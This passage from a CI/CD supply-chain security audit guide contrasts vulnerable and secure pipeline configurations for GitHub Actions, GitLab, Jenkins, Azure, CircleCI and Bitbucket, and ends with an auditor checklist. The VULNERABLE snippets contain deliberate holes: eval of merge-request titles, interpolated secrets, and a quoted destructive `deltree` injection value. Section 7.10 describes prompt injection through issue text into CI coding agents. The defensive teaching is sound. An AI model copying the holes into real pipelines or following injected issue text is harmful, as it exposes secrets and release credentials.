      - run: npm ci --ignore-scripts && npm test
```
"Require approval for external contributors" does **not** gate `pull_request_target`; use an environment with required reviewers if privileged steps are truly needed.

### 7.3 `workflow_run` artifact poisoning
- **Attack:** unprivileged `pull_request` job uploads an artifact (attacker-controlled); privileged `workflow_run` job downloads it and executes or `source`s it, or writes it into `$GITHUB_ENV`/`$GITHUB_OUTPUT`/a comment command.
- **Grep:** `on: workflow_run` + `actions/download-artifact` / `dawidd6/action-download-artifact` followed by `run:` using extracted files, `>> $GITHUB_ENV`, `unzip` into the workspace.
- **Fix:** treat artifacts strictly as data: download to `${{ runner.temp }}`, validate format (e.g., a number via regex), never execute; never check out `github.event.workflow_run.head_sha` and build it with privileges.

### 7.4 Unpinned actions (CICD-SEC-3/8)
```yaml
uses: tj-actions/changed-files@v45        # VULNERABLE: tag was repointed in Mar 2025
uses: some/action@main                    # VULNERABLE: branch
uses: tj-actions/changed-files@<40-char-sha>  # v46.0.1  SECURE: SHA from the upstream repo (not a fork), comment the version
```
Bump with Dependabot (`package-ecosystem: github-actions`) or Renovate `helpers:pinGitHubActionDigests`. Dependabot *alerts* do not cover SHA-pinned actions; version updates do. **Workflow lockfile** (generally available since 28 Oct 2026): `.github/workflows/actions.lock`, made with `gh actions-lock` and never edited by hand, pins the actions of each onboarded workflow *and the actions those use*. GitHub calls it stronger than SHA pinning. A tag in a workflow that the lockfile covers is therefore not an unpinned finding. It does not cover reusable workflow calls (pin those by SHA), and the announcement does not list GitHub Enterprise Server. Also pin `container:`/`services:` images and `docker://` actions by `@sha256:`. Never invent a commit SHA or digest or write one from memory: look it up from the upstream repo or registry. With no network, leave the finding `open` with an expected-failure test naming the finding and hand the developer the lookup command (audit-methodology-and-reporting.md, safe-fix protocol 13).
- **Impostor commit behind a SHA pin (CWE-345):** GitHub serves a commit that exists only in a fork under the parent's name, so `uses: org/action@<sha>` can run code the owner never accepted. Check that the SHA is on a branch or tag of that repo: `zizmor` audit `impostor-commit` (needs network), or compare it with the commit behind the release tag. Look hard at PRs that change only a SHA, or whose version comment does not match it. The lockfile rejects such commits.
- **Repojacking (CWE-672):** when an account is renamed or deleted, anyone can register the old name, recreate the repo and serve code to every `uses:`, submodule, git dependency or Go import that still has it. List the owners: `rg --no-filename -o --hidden -g '.github/**/*.y*ml' -g 'action.y*ml' 'uses:\s*["\x27]?([\w.-]+/[\w.-]+)' -r '$1' . | sort -u`. If `gh api repos/<owner>/<repo> --jq .full_name` returns another name or 404, the reference is stale. Fix: use the current name, pin the commit, and keep your own old names registered.

### 7.5 Token permissions (CICD-SEC-5)
- **Attack:** no `permissions:` block inherits the repo/org default, which on older orgs is read/write-all; any injected step can push code, create releases, or approve PRs.
```yaml
# VULNERABLE: no permissions block; static cloud keys
env:
  AWS_ACCESS_KEY_ID: ${{ secrets.AWS_ACCESS_KEY_ID }}
  AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}
# SECURE
permissions: {}
jobs:
  deploy:
    environment: production            # required reviewers + env-scoped secrets
    runs-on: ubuntu-latest
    permissions: { contents: read, id-token: write }   # id-token only here
    steps:
      - uses: aws-actions/configure-aws-credentials@<sha>  # vX.Y.Z
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-deploy
          aws-region: us-east-1
```
Org/repo settings: default token read-only; "Allow GitHub Actions to create and approve pull requests" off.

### 7.6 OIDC federation trust (CICD-SEC-2/6)
- **Attack:** trust policy accepts `repo:org/*` or `repo:org/app:*`, so any branch, fork-PR-context workflow, or other repo can assume the deploy role. A pattern without the slash (`repo:org*`) also matches **other organisations** whose name starts with `org`; anyone can register one.
```jsonc
// VULNERABLE
"Condition": { "StringLike": { "token.actions.githubusercontent.com:sub": "repo:org/*" } }
// SECURE
"Condition": { "StringEquals": {
  "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
  "token.actions.githubusercontent.com:sub": "repo:org@<owner-id>/app@<repo-id>:environment:production" } }
// Repo created before 15 Jul 2026 that has not opted in, and GitHub Enterprise Server: "repo:org/app:environment:production"
```
- **Subject format:** GitHub repos created, renamed or transferred after 15 Jul 2026 send the owner and repo IDs in `sub`; older repos keep the name-only form until they opt in. A name-only subject can be recreated by whoever registers the old name later, so opt in and update the policy together. Match the exact subject the repo sends. Never repair an access error with `*`, and never wildcard the IDs.
- `repo:org/app:pull_request` (sent by a pull-request job without an environment) in a deploy role is a finding: every PR job can assume it.

Same principle for GCP Workload Identity Federation (`attribute.repository` + ref/environment condition), Azure federated credentials (exact subject), and npm/PyPI trusted publishing (specific workflow file + environment).

### 7.7 Cache poisoning
- **Attack:** fork-triggered run writes a poisoned dependency store/build cache under a key the release workflow later restores (TanStack).
- **Grep:** `actions/cache`, `setup-node`/`setup-python` with `cache:`, pnpm/Gradle/ccache caches in both PR-triggered and release workflows with overlapping keys.
- **Fix:** release/publish jobs build without restoring caches (or use the `cache-mode` controls, GA Sep 2026: syntax verify); never run untrusted code under `pull_request_target`. GitHub issues read-only cache tokens to untrusted triggers since Jun 2026.

### 7.8 Self-hosted runners and comment bots
- Self-hosted runners on public repos: any fork PR can run code on your network; non-ephemeral runners keep poisoned state between jobs. Fix: GitHub-hosted for untrusted work; ephemeral/JIT runners; separate runner groups for trusted vs untrusted; restricted egress.
- `issue_comment` / `repository_dispatch` bots (`/deploy`, `/test`): check the commenter's *actual* permission via API (`repos/{o}/{r}/collaborators/{u}/permission` >= write), not `author_association`; capture the head SHA at comment time and abort if the PR changed (TOCTOU); allow-list command arguments.
```yaml
# VULNERABLE: anyone can comment; fork code runs with base-repo secrets and a write token
on: issue_comment
jobs:
  test:
    if: contains(github.event.comment.body, '/test')
    runs-on: ubuntu-latest
    steps:
      - run: gh pr checkout ${{ github.event.issue.number }} && make test
        env: { GH_TOKEN: "${{ github.token }}" }
```
Safer shape: the comment job only verifies permission and dispatches; the build of PR code runs in an unprivileged `pull_request`-style job with `permissions: { contents: read }`, no secrets, and the head SHA captured at comment time.

### 7.9 GitHub platform changes 2025-2026 (dates from changelog/Wiz; check before relying on them)
- 8 Dec 2025: `pull_request_target` always runs the workflow from the default branch.
- 18 Jun 2026: `actions/checkout@v7` refuses fork head/merge code under `pull_request_target` and PR-triggered `workflow_run`; opt-out `allow-unsafe-pr-checkout`. Backported 20 Jul 2026 to v2.8.0, v3.7.0, v4.4.0, v5.1.0, v6.1.0. **A SHA pin to a pre-patch commit (e.g. v4.3.0) has no protection**: pinning can freeze in a vulnerable version.
- 26 Jun 2026: read-only cache tokens for untrusted triggers. Sep 2026: `cache-mode` controls and Workflow Execution Protections (event policies, actor rules) GA.
- 2 Dec 2026: `pull_request_target` blocked by default in public repos unless an Actions event policy allows it. **Verify** enforcement actually took effect; private/internal repos, GHES, and `workflow_run` are not covered.
- 15 Jul 2026: OIDC subjects with owner and repo IDs for new, renamed and transferred repos (§7.6). 28 Oct 2026: workflow lockfiles GA (§7.4).
- Still exploitable after all of the above: explicit opt-ins, legacy pins, custom checkouts (`git clone`, `gh pr checkout`), comment bots, script injection, artifact poisoning, self-hosted runner persistence.

Lint: `zizmor .github/workflows/`, CodeQL `actions` language queries, Scorecard Dangerous-Workflow.

### 7.10 AI agents in workflows (CICD-SEC-4, LLM01, LLM03:2026, ASI01)
- **Attack:** an outsider opens an issue or PR; its text reaches the prompt of a coding agent in the workflow, and the agent runs commands with the job's token and secrets, or poisons a cache that a release job restores. No shell parses the text, so §7.1's fix does not help: moving it to `env:` changes nothing.
- **Check:** workflows started by `issues`, `issue_comment`, `discussion`, `pull_request_target`, or a schedule that reads issues. Event text in `prompt:` is a finding, and so is a prompt that tells the agent to fetch the issue itself. Then read: who may trigger it, which tools it has, `permissions:`, secrets and OIDC in the job, shared caches, whether PR code (with its own agent settings, §2.6) is checked out.
- **Settings that open it up:** `claude-code-action` needs write access by default; `allowed_non_write_users` removes that check and names in `allowed_bots` are not checked for permission. `codex-action`: `allow-users`, `allow-bots`. Any agent: `--dangerously-skip-permissions`, `--yolo`, `danger-full-access`. Verify names against the version in use.
- **Fix:** only people with write access can start it; `permissions: { contents: read }`; no deploy or publish secret and no `id-token` in that job; read tools plus one narrow comment command, no general shell; no cache shared with release jobs. The agent's result goes as an artifact to a second job without a model, which validates it and does the write.
- **Severity:** critical when an outsider can reach a publish or deploy credential. **Test:** an issue from an account without write access starts no agent run; a dry run shows the job's token cannot push.

### 7.11 Small workflow mistakes with large effect
- **Environment files (CWE-74):** `$GITHUB_ENV`, `$GITHUB_PATH` and `$GITHUB_OUTPUT` are read line by line, so a line break in a PR title, file or artifact adds a variable such as `LD_PRELOAD` or `BASH_ENV`, or a search path, that runs code in a later step. This holds for every untrusted source, not only §7.3. Blocking names fails. Accept a strict pattern first (`^[0-9]+$` for a PR number); keep free text in a file and pass the file.
- **Too many secrets:** `secrets: inherit` hands a reusable workflow every secret; pass named ones, above all to another org. `toJSON(secrets)` puts all of them in one step: remove it. Secrets in workflow-level `env:` reach every step.
- **Spoofable bot check (CWE-290):** `github.actor == 'dependabot[bot]'` says who caused the last event, not who wrote the code. Test `github.event.pull_request.user.login` and that the head repo is this repo, and never unlock secrets or auto-merge on that alone.
- **Token in an artifact (CWE-522):** `actions/checkout` keeps the job token for later steps, in `.git/config` before v6 and in a file under `$RUNNER_TEMP` since. Uploading the whole workspace can publish it, with `.env` and `.npmrc`; newer `upload-artifact` skips hidden files unless `include-hidden-files: true`. Upload the build folder only and set `persist-credentials: false`.

## 8. Other CI systems: vulnerable vs secure

Checked against vendor docs (GitLab, Jenkins, Microsoft Learn, CircleCI, Atlassian) in Dec 2026; UI setting names move, so quote them as "verify". The questions are the same as §7 on every system: (1) can untrusted PR/MR or branch code run where secrets, deploy runners or cloud roles are reachable; (2) does attacker text (branch name, title, commit message, parameter) get spliced into a script; (3) are includes, images, plugins and shared code pinned; (4) are cloud credentials short-lived and bound to one repo + protected ref/environment. Map findings to the same CICD-SEC IDs (§6).

**Repo vs server rule.** Most of the controls below live in the CI server's UI or API, not in the repo. From code you can prove a *dangerous pattern* (a finding) but not a *safe setting*. List each unseen setting in the report as "manual verification needed", ask the user to confirm it (screenshot, API export or config-as-code file), and never write "protected" or "restricted" on the strength of the YAML alone.

### 8.1 GitLab CI (`.gitlab-ci.yml`, `include:`d files)

| Pattern | Risk | Fix |
|---|---|---|
| `eval`, `sh -c "$X"` or unquoted use of `$CI_MERGE_REQUEST_TITLE`, `$CI_COMMIT_MESSAGE`, `$CI_COMMIT_REF_NAME`, `$CI_MERGE_REQUEST_SOURCE_BRANCH_NAME`; `$[[ inputs.x ]]` inside `script:` | Attacker text becomes shell (CICD-SEC-4). Inputs are interpolated into the config text before the job runs (injection via inputs is auditor inference) | Quote as data (`printf '%s\n' "$VAR"`); typed `spec:inputs` with `options:`/`regex:`; pass inputs through `variables:` |
| `include: remote:` without `integrity:`; `include: project:` without `ref:` (defaults to HEAD) or with a branch; component `@~latest`/`@1` | Template owner (or whoever compromises it) runs code with your variables | `ref:` = full 40-char SHA or protected tag; `integrity: 'sha256-…'` on remote includes (17.9+); component pinned to an exact version or SHA |
| Secrets as plain CI/CD variables, not **Protected** | Anyone who can push any branch edits `.gitlab-ci.yml` and prints them; masking does not stop `env`/`curl` exfiltration | Protect variable + "Masked and hidden"; protected branches/tags; better: `id_tokens` or an external secrets manager |
| Fork MR pipeline run in the parent project | Fork pipelines run in the fork without parent variables by default; when a parent member runs one in the parent project, fork code gets the parent's variables and runners (docs also say protected variables/runners are withheld from fork pipelines: verify for the installed version) | Review the diff, including CI config, before running; disable `ci_allow_fork_pipelines_to_run_in_parent_project` (projects API) |
| Pipeline variables accepted from any trigger and used in `script:`/`rules:` | Caller overrides variables to change job behaviour | "Minimum role to use pipeline variables" (`ci_pipeline_variables_minimum_override_role`) = `no_one_allowed`; use inputs |
| `CI_JOB_TOKEN` used cross-project; allowlist set to "All groups and projects"; "Allow Git push requests to the repository" on | Token runs with the triggering user's access; a wide allowlist lets other projects' jobs reach this one | Keep the default allowlist (own project only); add projects one by one; push via job token off |
| Deploy job without `environment:`/protected-runner `tags:`; `docker:dind`, `privileged` runners, shell executors shared between projects | Untrusted branches share a runner (and its Docker socket, caches, cloud role) with deploys | Protected runners for protected refs only; protected environments with approvals; ephemeral executors |

Snippet (the fixed job combines the fixes):
```yaml
# VULNERABLE
include:
  - remote: https://example.com/ci-template.yml    # mutable, unpinned
deploy:
  image: alpine:latest
  script:
    - eval "echo $CI_MERGE_REQUEST_TITLE"            # MR title becomes code
    - aws s3 sync dist s3://bucket                   # static AWS_* CI/CD variables, readable from any branch
# SECURE
include:
  - project: platform/ci-templates
    ref: <40-char-commit-sha>
    file: /deploy.yml
deploy:
  image: alpine@sha256:<digest>
  id_tokens:
    AWS_TOKEN: { aud: sts.amazonaws.com }            # short-lived OIDC token; aud is checked by the cloud role
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
  environment: production
  tags: [protected-deploy-runner]
  script:
    - printf '%s\n' "$CI_COMMIT_TITLE"               # data only, quoted
```
- **OIDC:** default `sub` is `project_path:{group}/{project}:ref_type:{type}:ref:{branch_name}`. The cloud trust policy must pin the exact project (prefer `project_id`/`namespace_id`, which survive renames) plus `ref_protected: true` or a protected `environment`. `project_path:group/*` or no ref condition = any branch of any project in the group can assume the role. In MR pipelines `project_path` and `ref` are the *source* project and branch. AWS on self-managed GitLab can only condition on `sub`.
- **Not visible in the repo (ask):** variable Protected/Masked/Hidden flags and environment scopes; protected branches, tags and environments; runner registration (`config.toml`: executor, `privileged`, protected); job-token allowlist; minimum role for pipeline variables; fork-pipeline setting; who holds Maintainer.

### 8.2 Jenkins (`Jenkinsfile` declarative and scripted, `vars/*.groovy` shared libraries)

| Pattern | Risk | Fix |
|---|---|---|
| `sh "… ${params.X}"`, `"${env.CHANGE_TITLE}"`, `"${BRANCH_NAME}"` (double-quoted GString in `sh`/`bat`/`powershell`) | Groovy expands the value before the shell starts: command injection on the agent (Jenkins docs compare it to SQL injection) | Single-quoted script; the shell reads the env var: `sh 'echo "$X"'`; `choice` parameters instead of free strings |
| `withCredentials`/`environment { K = credentials('id') }` secret used inside a double-quoted string | Secret lands in process arguments (`ps`), log masking can be bypassed, metacharacters in the secret execute | `sh 'curl -H "Authorization: Bearer $TOKEN" …'`. Masking only prevents accidental exposure |
| Multibranch/org-folder job building fork PRs with trust "Everyone", or a credentialed stage that runs for change requests | Trusted PR = attacker's `Jenkinsfile` runs. Even when the `Jenkinsfile` comes from the target branch (untrusted PR), `make`/`npm test`/Gradle scripts from the PR run inside any `withCredentials` block | Trust "From users with Admin or Write permission" (or "Nobody"); `when { not { changeRequest() } }` on credentialed stages; folder-scoped credentials so PR jobs cannot name deploy secrets (scoping: verify in the UI) |
| `@Library('lib')` with no version or `@main`; `library(...)`/`load`/`evaluate` of workspace files; `@Grab` | Global *trusted* libraries run outside the Groovy sandbox with full Jenkins API access: anyone who can push to that library repo owns Jenkins. Folder-scoped libraries are always sandboxed | Pin `@Library('lib@<sha-or-tag>')`; "Allow default version to be overridden" off for trusted libraries; protect the library repo like the controller; no `@Grab` |
| Sandbox unchecked for inline pipelines; broad In-process Script Approval entries (`Runtime.exec`, `ProcessBuilder`, `GroovyShell.evaluate`, reflection) | Approved signatures are global, not per job: any sandboxed script can then use them | Keep the sandbox on; reject unsafe signatures; move privileged logic into a reviewed trusted library |
| `agent any`, `node { }` without a label, `node('built-in')`/`'master'` | A build on the controller's built-in node reads the controller file system with the Jenkins process's rights (credentials store, keys, other jobs' config) | Built-in node executors = 0; labelled, ephemeral agents; separate agents for PR builds and deploys. Agent-to-controller access control is always on since 2.326 |
| `agent { docker { image 'x:latest' } }`; plugin list without versions | Mutable image or plugin runs with job credentials or controller rights | Digest-pinned images; pinned, patched plugins (plugin advisories are a top Jenkins compromise route) |

```groovy
// VULNERABLE: free-text parameter and secret are interpolated by Groovy; runs on any node, for any branch or PR
pipeline { agent any
  parameters { string(name: 'TAG') }
  stages { stage('publish') { steps {
    withCredentials([string(credentialsId: 'registry-token', variable: 'TOKEN')]) {
      sh "./publish.sh --tag ${params.TAG} --token ${TOKEN}"
    } } } } }
// SECURE: pinned library, labelled agent, constrained parameter, single quotes, no PR builds near the credential
@Library('ci-lib@<commit-sha>') _
pipeline { agent { label 'ephemeral-release' }
  parameters { choice(name: 'TAG', choices: ['latest', 'next']) }
  stages { stage('publish') {
    when { allOf { branch 'main'; not { changeRequest() } } }
    steps { withCredentials([string(credentialsId: 'registry-token', variable: 'TOKEN')]) {
      sh './publish.sh --tag "$TAG"'          // params and TOKEN reach the script as env vars; publish.sh reads $TOKEN
    } } } } }
```
- **Short-lived cloud credentials:** Jenkins core has no OIDC issuer. Options are a plugin that issues ID tokens as credentials, or the agent's own cloud identity (instance profile, workload identity). Plugin names and claims: verify against current docs. With agent identity, every job that can run on that agent gets the role, so isolate deploy agents by label and folder.
- **Not visible in the repo (ask):** fork PR trust strategy and branch-source traits; credential scopes (global vs folder); whether libraries are global-trusted or folder-level and their default version; script approvals; built-in node executor count; authorization matrix (who can configure jobs, run Replay, or use the script console); plugin versions. Visible only if the repo holds Job DSL or JCasC YAML: then audit those files.

### 8.3 Azure Pipelines (`azure-pipelines.yml`, templates)

| Pattern | Risk | Fix |
|---|---|---|
| Macro `$(var)` inside `script:`/`bash:`/`pwsh:` or task `arguments:` where the value is attacker- or user-settable: `$(Build.SourceVersionMessage)`, `$(System.PullRequest.SourceBranch)`, `$(Build.SourceBranchName)`, queue-time variables | The value is pasted into the script text before the shell runs (Microsoft's example: a variable set to `Debug & deltree /y c:`) | Map to `env:` and quote; "Limit variables that can be set at queue time" and "Enable shell tasks arguments validation" on; `readonly: true` variables |
| `${{ parameters.x }}` with `type: string` (or untyped) spliced into a script | Template expressions are expanded at compile time into the YAML: same injection for whoever can queue a run (auditor inference from the expansion model) | Typed parameters with `values:` allow-lists; pass through `env:` |
| Step prints untrusted text that may contain `##vso[task.setvariable …]` | Logging command sets variables for later steps | `target: { commands: restricted, settableVariables: [...] }` on steps that handle untrusted data |
| GitHub fork PR builds with "Make secrets available to builds of forks" or "Make fork builds have the same permissions as regular builds"; fork builds on self-hosted agents | The YAML that runs is the PR's version; secrets and a full token go to fork code; self-hosted agents keep state and sit inside the network | Keep both off (default); "Require a team member's comment before building a pull request"; Microsoft-hosted agents for forks |
| Service connection or variable group with "Grant access permission to all pipelines" / open access; secret-based service principal; subscription-wide Contributor | Any pipeline, or any branch's edited YAML, can deploy with it. A user with only Create Branch can change the YAML that runs | Per-pipeline permissions; checks on the resource: Approvals, Branch control, Required template; workload identity federation; scope to a resource group; Key Vault-backed variable groups |
| Deploy from a plain `job` (no `environment:`), or an environment with no checks | Approvals and checks never fire | `deployment` job targeting an environment that has checks; `extends:` a central template enforced by the Required template check |
| `persistCredentials: true`; `$(System.AccessToken)` mapped into scripts; job authorization scope = collection | Later steps (dependencies' install scripts, tests) can read the OAuth token from git config and reach other repos/projects | Leave the default (false); "Limit job authorization scope to current project…" and "Protect access to repositories in YAML pipelines" on |
| `resources.repositories` template repo with no `ref` or a branch; `container:` images by tag; Marketplace tasks as `Name@2` | Mutable template, image or task code runs with the pipeline's resources | `ref: refs/tags/<tag>` on a protected repo (tags can move; whether a commit SHA is accepted: verify); image digests; restrict Marketplace tasks at org level |

```yaml
# VULNERABLE
steps:
- checkout: self
  persistCredentials: true
- script: |
    echo "PR from $(System.PullRequest.SourceBranch): ${{ parameters.note }}"
    ./deploy.sh $(DEPLOY_PASSWORD)
# SECURE
parameters:
- { name: ring, type: string, default: canary, values: [canary, prod] }
steps:
- checkout: self                         # token not persisted
- script: printf 'PR from %s\n' "$SRC"
  env: { SRC: $(System.PullRequest.SourceBranch) }
- task: AzureCLI@2                       # deploy belongs in a deployment job with environment: + checks
  inputs:
    azureSubscription: prod-wif          # workload identity federation service connection, per-pipeline permission
    scriptType: bash
    scriptLocation: inlineScript
    inlineScript: ./deploy.sh "$RING"
  env: { RING: '${{ parameters.ring }}' }
```
- Secret variables are not exported to scripts automatically; they must be mapped with `env:`. Never pass them as command-line arguments (logs, process list); log scrubbing is best effort.
- **Not visible in the repo (ask):** fork-build and comment-trigger settings; the organization/project toggles named above; service connection type, scope and pipeline permissions; variable group contents and permissions; environment checks; branch policies and build validation; agent pool type and the account agents run as; Classic (UI-defined) build and release pipelines, which never appear in the repo at all.

### 8.4 CircleCI (`.circleci/config.yml`)

| Pattern | Risk | Fix |
|---|---|---|
| "Pass secrets to builds from forked pull requests" on (Project Settings > Advanced) | Fork code receives project env vars, deploy and user keys, SSH keys, and OIDC tokens; caches are shared with fork builds | Keep off (default). "Build forked pull requests" alone is the unprivileged mode. Whether contexts are also passed: verify |
| `context:` whose only group is the default "All members", with no restrictions | Any org member who can push a branch to any project adds `context: prod` to the config and prints the secrets | Restrict by security group **and** project **and** expression (`pipeline.git.branch == "main"`); restrictions are ANDed and fail closed |
| `type: approval` job treated as the gate for production secrets | Any project member can approve; a restricted context on the approval job does not limit who approves | Put the restricted context on the downstream deploy job |
| Orb at `@volatile`, `@dev:…`, or partial `@1`/`@1.2` | Orb code runs in your job with your secrets; `volatile`, dev and partial versions resolve to new code without a config change | Full semver `@1.2.3` (immutable in the registry); certified or private orbs; org-level orb restrictions (setting names: verify) |
| `<< pipeline.parameters.x >>` or `<< pipeline.git.branch >>` inside `run:` | Substituted into the command text at config compile time: shell injection from API-triggered parameters or a crafted branch name (auditor inference) | `enum` parameters; pass through `environment:` and quote, or use `"$CIRCLE_BRANCH"` |
| Static cloud keys in project env vars or contexts; `image: x:latest`; SSH reruns on jobs with secrets | Long-lived keys readable by every job that names the context; mutable images; SSH users can read env vars (masking is preventative only and skips values under 4 characters) | OIDC; image digests; contexts restricted as above |

```yaml
# VULNERABLE
orbs: { deploy: someorg/deploy@volatile }
jobs:
  ship:
    docker: [{ image: cimg/base:current }]
    steps:
      - run: echo "Shipping << pipeline.git.branch >>" && aws s3 sync dist s3://bucket   # static AWS_* from an unrestricted context
workflows: { main: { jobs: [{ ship: { context: prod } }] } }
# SECURE
jobs:
  ship:
    docker: [{ image: cimg/base@sha256:<digest> }]
    steps:
      - run: |
          printf 'Shipping %s\n' "$CIRCLE_BRANCH"
          aws sts assume-role-with-web-identity --role-arn "$ROLE_ARN" --role-session-name ci \
            --web-identity-token "$CIRCLE_OIDC_TOKEN_V3" --duration-seconds 900 > creds.json
workflows:
  main:
    jobs:
      - ship: { context: prod-restricted, filters: { branches: { only: main } } }   # context restricted to this project + main
```
- **OIDC:** issuer `https://oidc.circleci.com/org/<org-id>`; default `aud` is the org ID, so a trust policy that checks only issuer and audience lets **every project in the org** assume the role. Pin `oidc.circleci.com/project-id`, and a ref via the V2/V3 `sub` or `checkout-ref`/`vcs-ref` claims. If secrets are passed to forks, also pin `checkout-source`/`vcs-origin`.
- **Not visible in the repo (ask):** the two fork settings; context membership and restrictions; project env vars and SSH keys; org orb policy; config policies; who can trigger pipelines with parameters; self-hosted runner resource classes.

### 8.5 Bitbucket Pipelines (`bitbucket-pipelines.yml`)

| Pattern | Risk | Fix |
|---|---|---|
| Secrets as workspace or repository variables, used by branch or `pull-requests:` pipelines | Repository variables are available to anyone with write access: push a branch that edits the YAML and send them out. "Secured" only masks logs and hides the value in the UI | Deployment variables on an environment with deployment permissions (admins only or named branches; Premium plan); OIDC instead of stored keys |
| Deploy step without `deployment: <environment>` | No environment-scoped variables, no deployment permissions, no one-at-a-time lock | `deployment: production` on the step or stage; restrict the environment |
| `pipe: vendor/name:latest`, unknown third-party pipes, many variables passed | A pipe is a container that receives the variables you hand it; tags can be repointed | Exact pipe version from a trusted publisher; pass only what it needs; review the pipe source. Digest pinning via a `docker://` reference: verify |
| Static cloud keys in variables | Long-lived, usable from any branch | `oidc: true` on the step + role assumption with `$BITBUCKET_STEP_OIDC_TOKEN` |
| `image: name:latest`, `services:` by tag; `runs-on: self.hosted` shared by all branches | Mutable images; any branch reaches the runner's host and network | Digests; separate runners (labels) for deploy vs untrusted branches |

```yaml
# VULNERABLE: any branch or PR pipeline can read the keys; mutable pipe and image
image: atlassian/default-image:latest
pipelines:
  pull-requests:
    '**':
      - step:
          script:
            - pipe: someone/s3-deploy:latest
              variables: { AWS_ACCESS_KEY_ID: $AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY: $AWS_SECRET_ACCESS_KEY }
# SECURE
image: atlassian/default-image@sha256:<digest>
pipelines:
  branches:
    main:
      - step:
          deployment: production          # environment restricted to main/admins in repo settings
          oidc: true
          script:
            - pipe: atlassian/aws-s3-deploy:<exact-version>
              variables: { AWS_OIDC_ROLE_ARN: $AWS_ROLE_ARN, S3_BUCKET: my-bucket, LOCAL_PATH: dist }   # variable names: verify for the pipe version
```
- **Fork PRs:** per Atlassian's pipeline start conditions, PRs from forks do not trigger pipelines in the destination repository. The exposure is same-repo: every user with write access, and any workaround that copies fork commits onto a branch in the main repository before review.
- **OIDC:** `sub` is `{REPO_UUID}[:{ENVIRONMENT_UUID}]:{STEP_UUID}`; `aud` identifies the workspace. Pin the repository UUID and, for production roles, the environment UUID (`{REPO_UUID}:{ENV_UUID}:*`). A policy that checks only `aud` trusts every repository in the workspace. Whether OIDC is opt-in or on by default differs between doc pages: verify.
- **Not visible in the repo (ask):** variable levels and Secured flags; deployment environments and their permissions; branch restrictions and merge checks; who has write/admin; runner registrations; the workspace plan (deployment permissions need Premium).

## 9. Branch protection and review (CICD-SEC-1)
Rulesets/branch protection on default **and release** branches and tags: required PR reviews (>= 1, dismiss stale approvals, require review from CODEOWNERS), required status checks, no force-push/deletion, restrict who can push tags; CODEOWNERS covering `.github/workflows/`, `.gitlab-ci.yml`, lockfiles, Dockerfiles, IaC; environments with required reviewers for publish/deploy; signed commits optional. These are repo settings: from code you can only verify CODEOWNERS and workflow content, so report settings as "manual verification needed" (or check with `gh api repos/{o}/{r}/rulesets` if authorized).

## 10. Auditor checklist

**Dependencies**
- [ ] Lockfile committed for every ecosystem; CI uses the frozen/locked install command from section 3; lockfile changes linted (`lockfile-lint`) and CODEOWNERS-reviewed.
- [ ] All lockfile `resolved`/source URLs on expected registry with integrity hashes; no `git+`, `http:`, tarball, or unknown hosts.
- [ ] No `*`/`latest`/open ranges on critical deps; cooldown configured (Renovate `minimumReleaseAge` / Dependabot cooldown).
- [ ] Install scripts blocked by policy (`ignore-scripts=true`/`--ignore-scripts`, pnpm `onlyBuiltDependencies`, Yarn `enableScripts: false`, Bun `trustedDependencies`; npm 12 `allowScripts` list with `strict-allow-scripts`); new `preinstall`/`postinstall` in diffs reviewed.
- [ ] Dependency confusion: internal names scoped and bound per scope/registry (`.npmrc` `@scope:registry`, uv `explicit` index, Poetry `explicit`, NuGet source mapping, Gradle `exclusiveContent`); no `--extra-index-url`; public names reserved.
- [ ] New dependency names checked for typosquats, age, maintainer changes, `MAL-` advisories.
- [ ] Lockfile diffs checked for new, unused transitive packages and for a changed commit under an unchanged version.
- [ ] Files that editors, agents, dev containers, shells and git hooks run by themselves are read, needed and under CODEOWNERS; no endpoint override or auto-approval in shared settings; no hidden characters (§2.6).
- [ ] Build-time code of new dependencies reviewed (§2.7); downloads checksum-verified; published packages have a file list (§2.8).
- [ ] SCA (npm audit / pip-audit / osv-scanner / trivy / grype / govulncheck / cargo audit) gated in CI; `npm audit signatures` passes.
- [ ] Dependabot/Renovate covers app deps, `github-actions`, and `docker`.

**Build integrity**
- [ ] SBOM (CycloneDX/SPDX) per release.
- [ ] Provenance (SLSA Build L2+, ideally L3) generated *and verified* at deploy with identity+issuer pinned.
- [ ] Trusted publishing / registry OIDC scoped to one workflow file + protected environment; no long-lived `NPM_TOKEN`/`PYPI_TOKEN`.
- [ ] The publish job only downloads and publishes: no install, build, test or cache restore next to `id-token: write`; the registry refuses old tokens.
- [ ] Release job does not restore caches or artifacts written by untrusted triggers.
- [ ] Scorecard run; Dangerous-Workflow, Token-Permissions, Pinned-Dependencies, Branch-Protection reviewed.

**Pipelines**
- [ ] No `pull_request_target`/`workflow_run`/`issue_comment`/`repository_dispatch` job that checks out or executes PR code; no `allow-unsafe-pr-checkout`.
- [ ] No `${{ github.event.* }}`/`head_ref`/`inputs.*` in `run:` or `github-script` (composite actions included), nor in an AI agent's prompt; GitLab: no `eval` of `$CI_MERGE_REQUEST_*`.
- [ ] Every `uses:` pinned to full SHA from upstream (checked to be no fork commit) or covered by `actions.lock`; `actions/checkout` at/after v4.4.0/v5.1.0/v6.1.0/v7; images by digest; GitLab `include:` pinned.
- [ ] Workflow-level `permissions: {}` or `contents: read`; per-job minimum; `id-token: write` only on deploy job; `persist-credentials: false`.
- [ ] OIDC `sub` pinned to repo + environment/ref; `aud` checked; no wildcards; owner and repo IDs in the subject where the repo sends them.
- [ ] No self-hosted runners on public repos; ephemeral/JIT; trusted and untrusted separated; egress restricted.
- [ ] Comment bots check real permission via API and pin head SHA.
- [ ] AI agents in CI: started only by people with write access, read-only token, no secrets, output written by a separate job (§7.10). No untrusted text in `$GITHUB_ENV`/`$GITHUB_PATH`/`$GITHUB_OUTPUT`; no `secrets: inherit` or `github.actor` bot checks (§7.11).
- [ ] Secrets: environment-scoped, one secret per value, never echoed; no static cloud keys.
- [ ] Branch protection/rulesets on default and release branches; CODEOWNERS on workflows and lockfiles; deploy environments require reviewers.
- [ ] Audit-log streaming; alerts on new workflow files and secret changes.
- [ ] `zizmor`, CodeQL Actions, Scorecard run clean or findings triaged.
